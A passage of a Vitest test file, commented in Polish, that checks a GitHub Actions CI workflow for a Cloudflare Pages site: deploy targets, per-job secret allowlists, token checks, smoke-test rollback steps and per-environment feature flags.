// Kontrola workflow CI (.github/workflows/ci.yml): push na dev i ręczne uruchomienie na dev wdrażają
// Preview (job deploy-preview, środowisko preview), main tylko po push, akceptacji (job deploy-prod,
// środowisko production) i strażniku powtórek; tokeny Cloudflare wyłącznie w sekretach środowisk
// (MIX-1976 r2); pull requesty nigdy nie wdrażają, a Preview
// buduje się ze WSZYSTKIMI przełącznikami VITE_MM_* włączonymi (MIX-1411), produkcja tylko z tymi
// z WLACZONE_NA_PROD (MIX-1465, MIX-1833, MIX-1838, MIX-1896); konfigurator wyceny (MIX-1377) na produkcji wyłączony.
// Cel wdrożenia wyznacza skrypt scripts/ci-deploy-guard.sh (czuły na wielkość liter; jego testy:
// tests/scripts/ciDeployGuard.test.ts). Tu: prawdziwy plik YAML, też na wariantach psutych celowo
// (każda odmowa ma swojego dozwolonego bliźniaka).
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it, expect } from 'vitest';
import { parse } from 'yaml';

const root = path.resolve(__dirname, '../..');
const plik = path.join(root, '.github/workflows/ci.yml');

type Krok = {
  name?: string;
  id?: string;
  if?: string;
  uses?: string;
  run?: string;
  env?: Record<string, string>;
  with?: Record<string, string>;
  'continue-on-error'?: boolean;
};
type Zadanie = {
  env?: Record<string, string>;
  steps: Krok[];
  needs?: string | string[];
  if?: string;
  environment?: unknown;
  outputs?: Record<string, string>;
  [k: string]: unknown;
};
type Workflow = {
  on: { push: { branches: string[] }; pull_request?: { branches?: string[] } };
  env?: Record<string, string>;
  jobs: { ci: Zadanie; 'deploy-prod': Zadanie; 'deploy-preview': Zadanie } & Record<
    string,
    Zadanie
  >;
};

const wczytaj = (): Workflow => parse(fs.readFileSync(plik, 'utf8')) as Workflow;

const IF_PROD = "steps.target.outputs.target == 'prod'";
const IF_PREVIEW = "steps.target.outputs.target == 'preview'";
const RUN_TARGET = 'bash scripts/ci-deploy-guard.sh target >> "$GITHUB_OUTPUT"';
const RUN_GUARD = 'bash scripts/ci-deploy-guard.sh main-tip';
/** MIX-1976: wdrożenie produkcji w osobnym jobie ze środowiskiem production (wymagana akceptacja). */
const JOB_PROD = 'deploy-prod';
const IF_JOB_PROD = "needs.ci.outputs.target == 'prod'";
const OUTPUT_TARGET = '${{ steps.target.outputs.target }}';
const ARTEFAKT = 'dist-production';
const RUN_ENV_GUARD = 'node scripts/ci-env-guard.mjs';
const UPRAWNIENIA_PROD = { contents: 'read', deployments: 'write', actions: 'read' };
const KOMENDA_MAIN =
  'pages deploy dist --project-name=mixturemarketing-stona --branch=main --commit-dirty=true --commit-message="${{ steps.commit.outputs.msg }}" --commit-hash=${{ github.sha }}';
const KOMENDA_DEV =
  'pages deploy dist --project-name=mixturemarketing-stona --branch=dev --commit-dirty=true --commit-message="${{ steps.commit_dev.outputs.msg }}" --commit-hash=${{ github.sha }}';
/** MIX-1976 r2: wdrożenie Preview w osobnym jobie ze środowiskiem preview (token w sekrecie środowiska). */
const JOB_PREVIEW = 'deploy-preview';
const IF_JOB_PREVIEW = "needs.ci.outputs.target == 'preview'";
const ARTEFAKT_PREVIEW = 'dist-preview';
const UPRAWNIENIA_PREVIEW = { contents: 'read', deployments: 'write' };
/** MIX-2726: test dymny Preview + automatyczne wycofanie w osobnym jobie ze środowiskiem preview. */
const JOB_SMOKE = 'smoke-preview';
const UPRAWNIENIA_SMOKE = {
  contents: 'read',
  deployments: 'write',
  actions: 'read',
  issues: 'write',
};
const IF_PO_CZERWONYM = "failure() && steps.smoke.outcome == 'failure'";
const IF_PO_WYBORZE = "failure() && steps.wybor.outcome == 'success'";
const IF_PO_WYCOFANIU = "failure() && steps.wycofanie.outcome == 'success'";
/**
 * MIX-2726 r2 (B1): kroki przygotowania wycofania (id -> opis). Wgranie wolno tylko, gdy KAŻDY z nich
 * ma outcome success (jawny warunek krok po kroku, nie wspólne `failure() && steps.wybor…`).
 */
const KROKI_PRZYGOTOWANIA: Record<string, string> = {
  checkout_wyc: 'checkout wybranego SHA',
  pobranie_wyc: 'pobrania dist wybranego biegu',
  instalacja_wyc: 'instalacji zależności wersji',
  wrangler_wyc: 'wranglera poza drzewem',
  token_wyc: 'sprawdzenia tokenu',
  commit_wycofanie: 'commit message wycofania',
  straznik_wyc: 'strażnika Turnstile',
};
const IF_WYCOFANIA = [
  'failure()',
  ...['wybor', ...Object.keys(KROKI_PRZYGOTOWANIA)].map((id) => `steps.${id}.outcome == 'success'`),
].join(' && ');
/** Sekrety Access (service token): tylko w env kroków testu dymnego (MIX-2726 r2, W3). */
const SEKRETY_ACCESS = ['CF_ACCESS_CLIENT_ID', 'CF_ACCESS_CLIENT_SECRET'];
const KROKI_Z_ACCESS = ['smoke', 'smoke_po'];
/**
 * MIX-2739 (uwaga U1 MIX-2726, allowlista): dokładna lista i kolejność kroków joba smoke-preview.
 * Podpis kroku: `id:<id>`, a krok bez id: `uses:<akcja bez wersji>` albo `run:<polecenie>`.
 * Dodatkowy krok w dowolnym miejscu (np. między strażnikiem Turnstile a wgraniem, który podmienia
 * wycofanie/dist po sprawdzeniu), brak kroku albo inna kolejność = naruszenie.
 */
const KROKI_SMOKE = [
  'uses:actions/checkout',
  'uses:actions/setup-node',
  'id:smoke',
  'id:wybor',
  'id:checkout_wyc',
  'id:pobranie_wyc',
  'id:instalacja_wyc',
  'id:wrangler_wyc',
  'id:token_wyc',
  'id:commit_wycofanie',
  'id:straznik_wyc',
  'id:wycofanie',
  'id:smoke_po',
  'run:node scripts/preview-rollback.mjs alarm',
];
const podpisKroku = (k: Krok): string =>
  k.id !== undefined
    ? `id:${k.id}`
    : k.uses !== undefined
      ? `uses:${k.uses.replace(/@.*$/, '')}`
      : `run:${k.run ?? ''}`;
/**
 * Ocena warunku `if` kroku w zakresie, jaki używa job smoke-preview: koniunkcja `failure()` i
 * `steps.<id>.outcome == '<wynik>'`. Każda inna forma = wyjątek (test nie zgaduje znaczenia).
 */
function ocenWarunek(warunek: string, failure: boolean, wyniki: Record<string, string>): boolean {
  return warunek.split(' && ').every((t) => {
    if (t === 'failure()') return failure;
    const m = /^steps\.([a-z_]+)\.outcome == '(success|failure|cancelled|skipped)'$/.exec(t);
    if (!m) throw new Error(`nieznany człon warunku: ${t}`);
    return (wyniki[m[1]] ?? 'skipped') === m[2];
  });
}
const RUN_SMOKE =
  'node scripts/preview-smoke.mjs --url "$SMOKE_URL" --limit-s 100 --raport "$RUNNER_TEMP/smoke.json"';
const RUN_SMOKE_PO =
  'node scripts/preview-smoke.mjs --url "$SMOKE_URL" --limit-s 100 --raport "$RUNNER_TEMP/smoke-po.json"';
const RUN_WYBOR = 'node scripts/preview-rollback.mjs wybierz';
const RUN_ALARM = 'node scripts/preview-rollback.mjs alarm';
const KOMENDA_WYCOFANIA =
  'pages deploy dist --project-name=mixturemarketing-stona --branch=dev --commit-dirty=true --commit-message="${{ steps.commit_wycofanie.outputs.msg }}" --commit-hash=${{ steps.wybor.outputs.sha }}';
const URL_WGRANIA = '${{ steps.deploy.outputs.deployment-url }}';
/** Tokeny Cloudflare: wyłącznie sekrety środowisk (sekret repo CLOUDFLARE_API_TOKEN = naruszenie). */
const SEKRET_REPO = 'CLOUDFLARE_API_TOKEN';
const SEKRET_PROD = 'CLOUDFLARE_API_TOKEN_PRODUCTION';
const SEKRET_PREVIEW = 'CLOUDFLARE_API_TOKEN_PREVIEW';
/** Sekret Cloudflare -> jedyne środowisko, w którym wolno go użyć. */
const SRODOWISKO_SEKRETU: Record<string, string> = {
  [SEKRET_PROD]: 'production',
  [SEKRET_PREVIEW]: 'preview',
};
/** Allowlista sekretów per job (nazwy wielkimi literami; nieznany job = pusta lista). */
const SEKRETY_JOBU: Record<string, string[]> = {
  ci: [
    'ASYSTENT_RDZEN_DEPLOY_KEY',
    'GITHUB_TOKEN',
    'VITE_MM_PREONBOARD_KEY',
    'VITE_SANITY_PROJECT_ID',
    'VITE_STRIPE_PUBLISHABLE_KEY',
  ],
  [JOB_PREVIEW]: ['ASYSTENT_RDZEN_DEPLOY_KEY', 'CLOUDFLARE_ACCOUNT_ID', SEKRET_PREVIEW],
  [JOB_SMOKE]: [
    'ASYSTENT_RDZEN_DEPLOY_KEY',
    'CF_ACCESS_CLIENT_ID',
    'CF_ACCESS_CLIENT_SECRET',
    'CLOUDFLARE_ACCOUNT_ID',
    SEKRET_PREVIEW,
  ],
  [JOB_PROD]: ['ASYSTENT_RDZEN_DEPLOY_KEY', 'CLOUDFLARE_ACCOUNT_ID', SEKRET_PROD],
};
const API_TOKEN = (sekret: string) => `\${{ secrets.${sekret} }}`;
/** Krok sprawdzenia tokenu (fail-closed): dokładna treść dla środowiska i sekretu. */
const RUN_TOKEN = (env: string, sekret: string) =>
  [
    `if [ -z "\${CF_TOKEN:-}" ]; then echo "ci-token: ODMOWA: brak sekretu środowiska ${env} ${sekret}" >&2; exit 1; fi`,
    `case "$CF_TOKEN" in *[[:space:]]*) echo "ci-token: ODMOWA: sekret środowiska ${env} ${sekret} zawiera biały znak" >&2; exit 1;; esac`,
    `echo "ci-token: sekret środowiska ${env} obecny"`,
    '',
  ].join('\n');

/**
 * MIX-2744 (uwaga MIX-2739, allowlista TREŚCI): dokładna treść każdego kroku joba smoke-preview.
 * Krok porównany w całości (bez `name`, który nic nie wykonuje): dokładny zestaw kluczy i dokładne
 * `id`, `if`, `uses` (z wersją), `with`, `env`, `run`. Każdy inny klucz (`shell`, `working-directory`,
 * `continue-on-error`, `timeout-minutes`…), dodatkowy wpis w `with`/`env` (np. `preCommands`,
 * `BASH_ENV`, `repository`) albo inna wersja akcji = naruszenie (fail-closed).
 */
const ENV_ALARMU = {
  GITHUB_TOKEN: '${{ github.token }}',
  SMOKE_RAPORT: '${{ runner.temp }}/smoke.json',
  SMOKE_PO_RAPORT: '${{ runner.temp }}/smoke-po.json',
  WYBOR_OUTCOME: '${{ steps.wybor.outcome }}',
  WYBOR_SHA: '${{ steps.wybor.outputs.sha }}',
  WYCOFANIE_OUTCOME: '${{ steps.wycofanie.outcome }}',
  SMOKE_PO_OUTCOME: '${{ steps.smoke_po.outcome }}',
};
const ENV_ACCESS = {
  CF_ACCESS_CLIENT_ID: '${{ secrets.CF_ACCESS_CLIENT_ID }}',
  CF_ACCESS_CLIENT_SECRET: '${{ secrets.CF_ACCESS_CLIENT_SECRET }}',
};
const ACCOUNT_ID = '${{ secrets.CLOUDFLARE_ACCOUNT_ID }}';
const IF_WYBORU = "failure() && steps.wybor.outcome == 'success'";
const TRESC_KROKOW_SMOKE: Record<string, unknown>[] = [
  { uses: 'actions/checkout@v7' },
  {
    uses: 'actions/setup-node@v7',
    with: { 'node-version': '${{ env.NODE_VERSION }}', 'package-manager-cache': false },
  },
  {
    id: 'smoke',
    env: { SMOKE_URL: '${{ needs.deploy-preview.outputs.url }}', ...ENV_ACCESS },
    run: 'node scripts/preview-smoke.mjs --url "$SMOKE_URL" --limit-s 100 --raport "$RUNNER_TEMP/smoke.json"',
  },
  {
    id: 'wybor',
    if: "failure() && steps.smoke.outcome == 'failure'",
    env: { GITHUB_TOKEN: '${{ github.token }}' },
    run: 'node scripts/preview-rollback.mjs wybierz',
  },
  {
    id: 'checkout_wyc',
    if: IF_WYBORU,
    uses: 'actions/checkout@v7',
    with: { ref: '${{ steps.wybor.outputs.sha }}', path: 'wycofanie' },
  },
  {
    id: 'pobranie_wyc',
    if: IF_WYBORU,
    uses: 'actions/download-artifact@v8',
    with: {
      name: 'dist-preview',
      path: 'wycofanie/dist',
      'run-id': '${{ steps.wybor.outputs.run_id }}',
      'github-token': '${{ github.token }}',
    },
  },
  {
    id: 'instalacja_wyc',
    if: IF_WYBORU,
    'working-directory': 'wycofanie',
    env: { ASYSTENT_RDZEN_DEPLOY_KEY: '${{ secrets.ASYSTENT_RDZEN_DEPLOY_KEY }}' },
    run: 'bash "$GITHUB_WORKSPACE/scripts/ci-npm-ci.sh"',
  },
  {
    id: 'wrangler_wyc',
    if: IF_WYBORU,
    'working-directory': 'wycofanie',
    run: 'npm install --global --ignore-scripts --no-audit --no-fund wrangler@4.177.0 && npx --no-install wrangler --version',
  },
  {
    id: 'token_wyc',
    if: IF_WYBORU,
    env: { CF_TOKEN: '${{ secrets.CLOUDFLARE_API_TOKEN_PREVIEW }}' },
    run: RUN_TOKEN('preview', 'CLOUDFLARE_API_TOKEN_PREVIEW'),
  },
  {
    id: 'commit_wycofanie',
    if: IF_WYBORU,
    env: { WYBOR_SHA: '${{ steps.wybor.outputs.sha }}' },
    run: 'echo "msg=CI rollback $(printf \'%s\' "$WYBOR_SHA" | cut -c1-7) (dev)" >> "$GITHUB_OUTPUT"',
  },
  {
    id: 'straznik_wyc',
    if: IF_WYBORU,
    env: {
      CF_API_TOKEN: '${{ secrets.CLOUDFLARE_API_TOKEN_PREVIEW }}',
      CF_ACCOUNT_ID: ACCOUNT_ID,
      DIST_DIR: 'wycofanie/dist',
    },
    run: 'bash scripts/ci-turnstile-deploy.sh preview dev',
  },
  {
    id: 'wycofanie',
    if: "failure() && steps.wybor.outcome == 'success' && steps.checkout_wyc.outcome == 'success' && steps.pobranie_wyc.outcome == 'success' && steps.instalacja_wyc.outcome == 'success' && steps.wrangler_wyc.outcome == 'success' && steps.token_wyc.outcome == 'success' && steps.commit_wycofanie.outcome == 'success' && steps.straznik_wyc.outcome == 'success'",
    uses: 'cloudflare/wrangler-action@v4',
    with: {
      apiToken: '${{ secrets.CLOUDFLARE_API_TOKEN_PREVIEW }}',
      accountId: ACCOUNT_ID,
      wranglerVersion: '4',
      workingDirectory: 'wycofanie',
      command:
        'pages deploy dist --project-name=mixturemarketing-stona --branch=dev --commit-dirty=true --commit-message="${{ steps.commit_wycofanie.outputs.msg }}" --commit-hash=${{ steps.wybor.outputs.sha }}',
    },
  },
  {
    id: 'smoke_po',
    if: "failure() && steps.wycofanie.outcome == 'success'",
    env: { SMOKE_URL: '${{ steps.wycofanie.outputs.deployment-url }}', ...ENV_ACCESS },
    run: 'node scripts/preview-smoke.mjs --url "$SMOKE_URL" --limit-s 100 --raport "$RUNNER_TEMP/smoke-po.json"',
  },
  {
    if: "failure() && steps.smoke.outcome == 'failure'",
    env: ENV_ALARMU,
    run: 'node scripts/preview-rollback.mjs alarm',
  },
];
/** Dokładny zestaw kluczy joba smoke-preview (bez `defaults`, `env`, `container`, `services`…). */
const KLUCZE_JOBA_SMOKE = [
  'environment',
  'if',
  'name',
  'needs',
  'permissions',
  'runs-on',
  'steps',
  'timeout-minutes',
];
/** Postać kanoniczna (klucze obiektów posortowane rekurencyjnie) do porównania treści. */
const kanon = (x: unknown): string =>
  JSON.stringify(x, (_k, v: unknown) =>
    v && typeof v === 'object' && !Array.isArray(v)
      ? Object.fromEntries(Object.entries(v).sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0)))
      : v,
  );
/** Treść kroku do porównania: wszystko poza `name` (nazwa wyświetlana, gdy jest napisem). */
const trescKroku = (k: Krok): Record<string, unknown> => {
  const t: Record<string, unknown> = { ...k };
  if (typeof t.name === 'string') delete t.name;
  return t;
};
/** MIX-2744: naruszenia treści joba smoke-preview i poziomu workflow (wywołuje naruszeniaSmoke). */
function naruszeniaTresciSmoke(w: Workflow, z: Zadanie, e: string): string[] {
  const bledy: string[] = [];
  // `defaults` workflow działa też na kroki joba (np. shell no-op). Env workflow sprawdza MIX-1846/1976.
  if ('defaults' in w) bledy.push(`${e}: workflow ma defaults`);
  const klucze = Object.keys(z).sort();
  if (kanon(klucze) !== kanon(KLUCZE_JOBA_SMOKE))
    bledy.push(`${e}: klucze joba inne niż allowlista (${klucze.join(', ')})`);
  if (z['runs-on'] !== 'ubuntu-latest') bledy.push(`${e}: runs-on inne niż ubuntu-latest`);
  if (z['timeout-minutes'] !== 15) bledy.push(`${e}: timeout-minutes inne niż 15`);
  const kroki = z.steps ?? [];
  const n = Math.max(kroki.length, TRESC_KROKOW_SMOKE.length);
  for (let j = 0; j < n; j++) {
    const k = kroki[j];
    if (!k || kanon(trescKroku(k)) !== kanon(TRESC_KROKOW_SMOKE[j]))
      bledy.push(
        `${e}: treść kroku ${j} inna niż allowlista (${k ? kanon(trescKroku(k)) : 'brak kroku'})`,
      );
  }
  return bledy;
}

/** Zmienne VITE_MM_*, które są wartościami konfiguracji, nie przełącznikami funkcji. */
const NIE_PRZELACZNIKI = new Set(['VITE_MM_HUB_URL', 'VITE_MM_PREONBOARD_KEY']);
/**
 * Przełączniki wyłączone WSZĘDZIE, także w Preview (nie ma ich w kroku budowy; wpis w ci.yml =
 * „build: nieznany klucz”). MIX-2532 (Z13): „Gdzie jesteś w Google” na Places czeka na klucz Places.
 */
const WYLACZONE_WSZEDZIE = new Set(['VITE_MM_AUDYT_PLACES']);
/** Przełączniki włączone także na produkcji decyzją właściciela. */
const WLACZONE_NA_PROD = new Set([
  'VITE_MM_MOBILE_MENU_B', // MIX-1465: menu mobilne B
  'VITE_MM_VIEW_TRANSITIONS', // MIX-1311/MIX-1833: animacja przejść realizacji (akceptacja na Preview)
  // MIX-1311/MIX-1838: gotowe funkcje włączone jednym wdrożeniem (decyzja Jakuba 16.11)
  'VITE_MM_POWIAZANE', // MIX-1268: blok „Powiązane”
  'VITE_MM_COOKIE_BANNER_STATIC', // MIX-1579: baner ciasteczek w HTML
  'VITE_MM_TESTIMONIALS', // MIX-1326: opinie Google
  'VITE_MM_RZESZOW_SEKCJE', // MIX-1286: sekcje Rzeszów
  'VITE_MM_AI_SECTION', // MIX-1276: sekcja o AI i systemach
  'VITE_MM_PORTFOLIO_VIDEO', // MIX-1896: filmy poziome w portfolio na produkcji (Jakub, MIX-1953)
]);
/** Konfigurator wyceny w budowie (MIX-1377): Preview 1, produkcja i PR puste. */
const WYCENA_WYLACZONA_NA_PROD = [
  'VITE_MM_BOOKING_EMBED', // MIX-1814: harmonogram rozmów pod wynikiem (Z9)
  'VITE_MM_CONFIG_LINK',
  'VITE_MM_CONFIG_PREVIEW',
  'VITE_MM_LEAD_CONFIG', // MIX-1813: lead z konfiguracją (Z10)
  'VITE_MM_LIVE_PRICE_BAR',
  'VITE_MM_NEW_CLIENT_TIMELINE', // MIX-1816: oś czasu na ekranie wyniku (Z13)
  'VITE_MM_RESULT_CONTACT', // MIX-1815: ekran wyniku i przejście do kontaktu (Z11)
];
/** MIX-3274: czat na stronie: Preview 1, produkcja i PR puste do `TAK <SHA>`. */
const CZAT_TYLKO_PREVIEW = ['VITE_MM_ASYSTENT'];
/** Wszystkie przełączniki tylko-Preview z testem stałej 1: konfigurator i czat; posortowane. */
const TYLKO_PREVIEW = [...WYCENA_WYLACZONA_NA_PROD, ...CZAT_TYLKO_PREVIEW].sort();
/**
 * Preview 1 i produkcja 1, PR (cel none) pusty — wyrażenie WYRAZENIE_PREVIEW_I_PROD:
 * - strona /cennik/ (MIX-1855): od MIX-2077 (decyzja Jakuba MIX-2061 pkt 6A, 24.11);
 * - PsychON w sekcji dowodu /web-development/custom-app/ (MIX-1975): od MIX-2054 (OK Jakuba 24.11);
 * - K1 „Oś procesu” w sekcjach procesu podstron usług (MIX-1317): od MIX-4608;
 * - pięć funkcji wybranych przez właściciela 22.12 (WLACZONE_22_12).
 */
const WLACZONE_22_12 = [
  'VITE_MM_ARTYKULY_SPRZEDAZ', // dwa artykuły o SEO
  'VITE_MM_HERO_PRICE', // ceny „od” w hero
  'VITE_MM_HOME_SEO', // tytuł i opis strony głównej
  'VITE_MM_PORTFOLIO_NP_PSYCHON', // realizacja PsychON i karta Fundacji
  'VITE_MM_REALIZACJA_AIQP', // realizacja AI Q-PLAST
];
const WLACZONE_NA_PROD_BEZ_PR = new Set([
  'VITE_MM_CENNIK',
  'VITE_MM_CUSTOMAPP_PSYCHON',
  'VITE_MM_PROCESS_TIMELINE',
  ...WLACZONE_22_12,
]);
const WYRAZENIE_PREVIEW_I_PROD =
  "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod') && '1' || '' }}";
/** Audyt na żywo Z2 (MIX-2447): wynik ogólny bez e-maila, szczegóły po e-mailu; Preview 1, produkcja i PR puste. */
const AUDYT_NA_ZYWO_WYLACZONY_NA_PROD = ['VITE_MM_AUDYT_NA_ZYWO'];
/** Wszystkie przełączniki wyłączone na produkcji (kolejność alfabetyczna jak lista z kodu). */
const WYLACZONE_NA_PROD = [
  ...AUDYT_NA_ZYWO_WYLACZONY_NA_PROD,
  ...WYCENA_WYLACZONA_NA_PROD,
  ...CZAT_TYLKO_PREVIEW,
].sort();
const WYRAZENIE_PREVIEW = "${{ steps.target.outputs.target == 'preview' && '1' || '' }}";

const jestWdrozeniem = (k: Krok) => (k.uses ?? '').startsWith('cloudflare/wrangler-action');
/** Wdrożenia ze WSZYSTKICH jobów (MIX-1976: produkcja w deploy-prod, Preview w deploy-preview). */
const wdrozenia = (w: Workflow) =>
  Object.values(w.jobs ?? {}).flatMap((z) => (z.steps ?? []).filter(jestWdrozeniem));
/** MIX-2726: wdrożenia poza jobem wycofania (wycofanie sprawdza osobno naruszeniaSmoke). */
const wdrozeniaBezWycofania = (w: Workflow) =>
  Object.entries(w.jobs ?? {})
    .filter(([id]) => id !== JOB_SMOKE)
    .flatMap(([, z]) => (z.steps ?? []).filter(jestWdrozeniem));
// Kroki wdrożeń rozpoznajemy po nazwie (komenda bywa psuta w testach, więc nie po niej).
const wdrozenieMain = (w: Workflow) =>
  wdrozeniaBezWycofania(w).find((k) => !(k.name ?? '').includes('Preview dev'));
const krokiProd = (w: Workflow) => w.jobs[JOB_PROD]?.steps ?? [];
const krokiPreview = (w: Workflow) => w.jobs[JOB_PREVIEW]?.steps ?? [];
const wdrozenieDev = (w: Workflow) =>
  wdrozeniaBezWycofania(w).find((k) => (k.name ?? '').includes('Preview dev'));
const krokBuild = (w: Workflow) => w.jobs.ci.steps.find((k) => k.run === 'npm run build')!;
/** Zmienne środowiska kroku budowy (rozszerzalny słownik, żeby testy mogły je psuć). */
const zmienneBuildu = (w: Workflow): Record<string, string> => {
  const k = krokBuild(w);
  k.env = k.env ?? {};
  return k.env;
};

/** Przełączniki VITE_MM_* czytane przez kod aplikacji (bez testów, skryptów pomiarowych, dokumentów). */
function wszystkieZKodu(): string[] {
  const pomin = new Set([
    'node_modules',
    'dist',
    '.git',
    '.bieg',
    'tests',
    'scripts',
    'docs',
    'coverage',
    '.github',
    'studio-mixture-marketing',
    'public',
  ]);
  const znalezione = new Set<string>();
  const wzorzec = /VITE_MM_[A-Z0-9]+(?:_[A-Z0-9]+)*/g;
  const idz = (dir: string) => {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      if (e.isDirectory()) {
        if (!pomin.has(e.name)) idz(path.join(dir, e.name));
      } else if (/\.(tsx?|jsx?|mjs|cjs)$/.test(e.name) && !/\.(test|spec)\./.test(e.name)) {
        const tekst = fs.readFileSync(path.join(dir, e.name), 'utf8');
        for (const m of tekst.matchAll(wzorzec)) znalezione.add(m[0]);
      }
    }
  };
  idz(root);
  return [...znalezione].filter((n) => !NIE_PRZELACZNIKI.has(n)).sort();
}

/** Przełączniki, które muszą być w kroku budowy (z kodu, bez wyłączonych wszędzie). */
function przelacznikiZKodu(): string[] {
  return wszystkieZKodu().filter((n) => !WYLACZONE_WSZEDZIE.has(n));
}

/**
 * Wartość zmiennej budowy dla celu (`prod` | `preview` | `none`); nieznana postać wyrażenia = błąd.
 * Allowlista (MIX-1846, mutant M2): włączone wyłącznie dokładnie napis '1' albo wyrażenie
 * tylko-dla-celu; 'true', ' 1', '1 ', 'yes', same spacje, liczba 1 i bool true = błąd.
 */
function wartoscFlagi(wyrazenie: unknown, cel: string): string {
  if (typeof wyrazenie !== 'string')
    throw new Error(`nieznana postać wyrażenia flagi: ${JSON.stringify(wyrazenie)} (nie napis)`);
  if (wyrazenie === '1') return '1';
  // MIX-2054/MIX-2077: dokładnie dwa cele (kolejność stała), np. preview i prod; inne postacie = błąd.
  const m2 =
    /^\$\{\{ \(steps\.target\.outputs\.target == '(\w+)' \|\| steps\.target\.outputs\.target == '(\w+)'\) && '1' \|\| '' \}\}$/.exec(
      wyrazenie,
    );
  if (m2) return cel === m2[1] || cel === m2[2] ? '1' : '';
  const m = /^\$\{\{ steps\.target\.outputs\.target == '(\w+)' && '1' \|\| '' \}\}$/.exec(
    wyrazenie,
  );
  if (!m) throw new Error(`nieznana postać wyrażenia flagi: ${JSON.stringify(wyrazenie)}`);
  return cel === m[1] ? '1' : '';
}

/** Postać zmiennych konfiguracji w kroku budowy przypięta do obecnej (MIX-1846, forma O3/A10). */
const PRZYPIETE: Record<string, string> = {
  VITE_MM_PREONBOARD_KEY: '${{ secrets.VITE_MM_PREONBOARD_KEY }}',
  VITE_MM_HUB_URL: "${{ vars.VITE_MM_HUB_URL || 'https://api.mixturemarketing.pl' }}",
};
const WZOR_VITE_MM = /VITE_MM_/i;
const WZOR_BUDOWY = /\bvite\b[^\n]*\bbuild\b|\bnpm\s+run\s+build|\bnpm\s+run-script\s+build/;
const nazwaKroku = (k: Krok, i: number) => k.name ?? k.id ?? `#${i}`;

/**
 * MIX-1846 (allowlista, fail-closed): przełączniki i zmienne VITE_MM_* żyją WYŁĄCZNIE w env
 * kanonicznego kroku `npm run build` zadania ci. Sprawdzane są env całego workflow, env (i reszta
 * pól) każdego zadania oraz każdy krok każdego zadania: inny krok budowy, wpis w `run:`, zapis do
 * $GITHUB_ENV albo nieznany klucz VITE_MM_* w buildzie = naruszenie.
 */
function naruszeniaZasiegu(w: Workflow): string[] {
  const bledy: string[] = [];
  const build = krokBuild(w);
  const { jobs, ...reszta } = w;
  if (WZOR_VITE_MM.test(JSON.stringify(reszta)))
    bledy.push('workflow: VITE_MM_* poza krokiem budowy');
  for (const [id, zad] of Object.entries(jobs ?? {})) {
    const { steps, ...polaZadania } = zad;
    if (WZOR_VITE_MM.test(JSON.stringify(polaZadania)))
      bledy.push(`zadanie „${id}”: VITE_MM_* poza krokiem budowy`);
    (steps ?? []).forEach((k, i) => {
      const n = nazwaKroku(k, i);
      if (k === build) {
        const bezEnv: Partial<Krok> = { ...k };
        delete bezEnv.env;
        if (WZOR_VITE_MM.test(JSON.stringify(bezEnv)))
          bledy.push(`krok „${n}”: VITE_MM_* poza env kroku budowy`);
        return;
      }
      if (WZOR_VITE_MM.test(JSON.stringify(k)))
        bledy.push(`krok „${n}”: VITE_MM_* poza krokiem budowy`);
      if (WZOR_BUDOWY.test(String(k.run ?? '')))
        bledy.push(`krok „${n}”: budowa poza krokiem budowy`);
      if (/GITHUB_ENV/i.test(JSON.stringify(k))) bledy.push(`krok „${n}”: zapis do $GITHUB_ENV`);
    });
  }
  const env = build?.env ?? {};
  const znane = new Set([...przelacznikiZKodu(), ...NIE_PRZELACZNIKI]);
  for (const klucz of Object.keys(env))
    if (WZOR_VITE_MM.test(klucz) && !znane.has(klucz)) bledy.push(`build: nieznany klucz ${klucz}`);
  for (const [klucz, postac] of Object.entries(PRZYPIETE))
    if (env[klucz] !== postac)
      bledy.push(`${klucz}: zmieniona postać (przypięta do sekretu/zmiennej)`);
  return bledy;
}

const jestUploadem = (k: Krok) => (k.uses ?? '').startsWith('actions/upload-artifact');
// Przekazania dist rozpoznajemy po nazwie kroku (nazwa artefaktu bywa psuta w testach).
const artefaktProd = (w: Workflow) =>
  w.jobs.ci.steps.find((k) => jestUploadem(k) && (k.name ?? '').includes('(production)'));
const artefaktPreview = (w: Workflow) =>
  w.jobs.ci.steps.find((k) => jestUploadem(k) && (k.name ?? '').includes('(preview)'));
/** Krok sprawdzenia tokenu (id `token`) w jobie wdrożenia. */
const krokTokenu = (kroki: Krok[]) => kroki.find((k) => k.id === 'token');

/**
 * MIX-1976 r2 (fail-closed): krok sprawdzenia tokenu w jobie wdrożenia — dokładna treść, token
 * wyłącznie przez env CF_TOKEN z sekretu środowiska, przed wdrożeniem, bez warunku i bez
 * continue-on-error. `etykieta` = „job produkcji” | „job Preview”.
 */
function naruszeniaTokenu(kroki: Krok[], env: string, sekret: string, etykieta: string): string[] {
  const bledy: string[] = [];
  const t = krokTokenu(kroki);
  if (!t) return [`${etykieta}: brak kroku sprawdzenia tokenu`];
  if (t.run !== RUN_TOKEN(env, sekret))
    bledy.push(`${etykieta}: krok sprawdzenia tokenu zmieniony`);
  if (JSON.stringify(t.env) !== JSON.stringify({ CF_TOKEN: API_TOKEN(sekret) }))
    bledy.push(`${etykieta}: krok sprawdzenia tokenu nie bierze ${sekret} przez env`);
  if (t.if !== undefined) bledy.push(`${etykieta}: krok sprawdzenia tokenu ma warunek`);
  if ('continue-on-error' in t) bledy.push(`${etykieta}: krok sprawdzenia tokenu nieblokujący`);
  const iWd = kroki.findIndex(jestWdrozeniem);
  if (iWd >= 0 && kroki.indexOf(t) > iWd)
    bledy.push(`${etykieta}: sprawdzenie tokenu po wdrożeniu`);
  return bledy;
}

/**
 * MIX-1976 r2 (allowlista, fail-closed): Preview wdraża się wyłącznie w jobie deploy-preview ze
 * środowiskiem `preview` (wdrożenia tylko z dev), po jobie ci, tylko na celu preview, z artefaktu
 * dist-preview, tokenem z sekretu środowiska preview i po kroku sprawdzenia tokenu.
 */
function naruszeniaPreview(w: Workflow): string[] {
  const bledy: string[] = [];
  const up = artefaktPreview(w);
  if (!up) bledy.push('brak przekazania dist do joba Preview');
  else {
    if (up.if !== IF_PREVIEW) bledy.push('przekazanie dist Preview nie wymaga target=preview');
    if (up.with?.name !== ARTEFAKT_PREVIEW || up.with?.path !== 'dist')
      bledy.push('przekazanie dist Preview: zła nazwa albo ścieżka');
  }
  const p = w.jobs[JOB_PREVIEW];
  if (!p) {
    bledy.push(`brak joba ${JOB_PREVIEW}`);
    return bledy;
  }
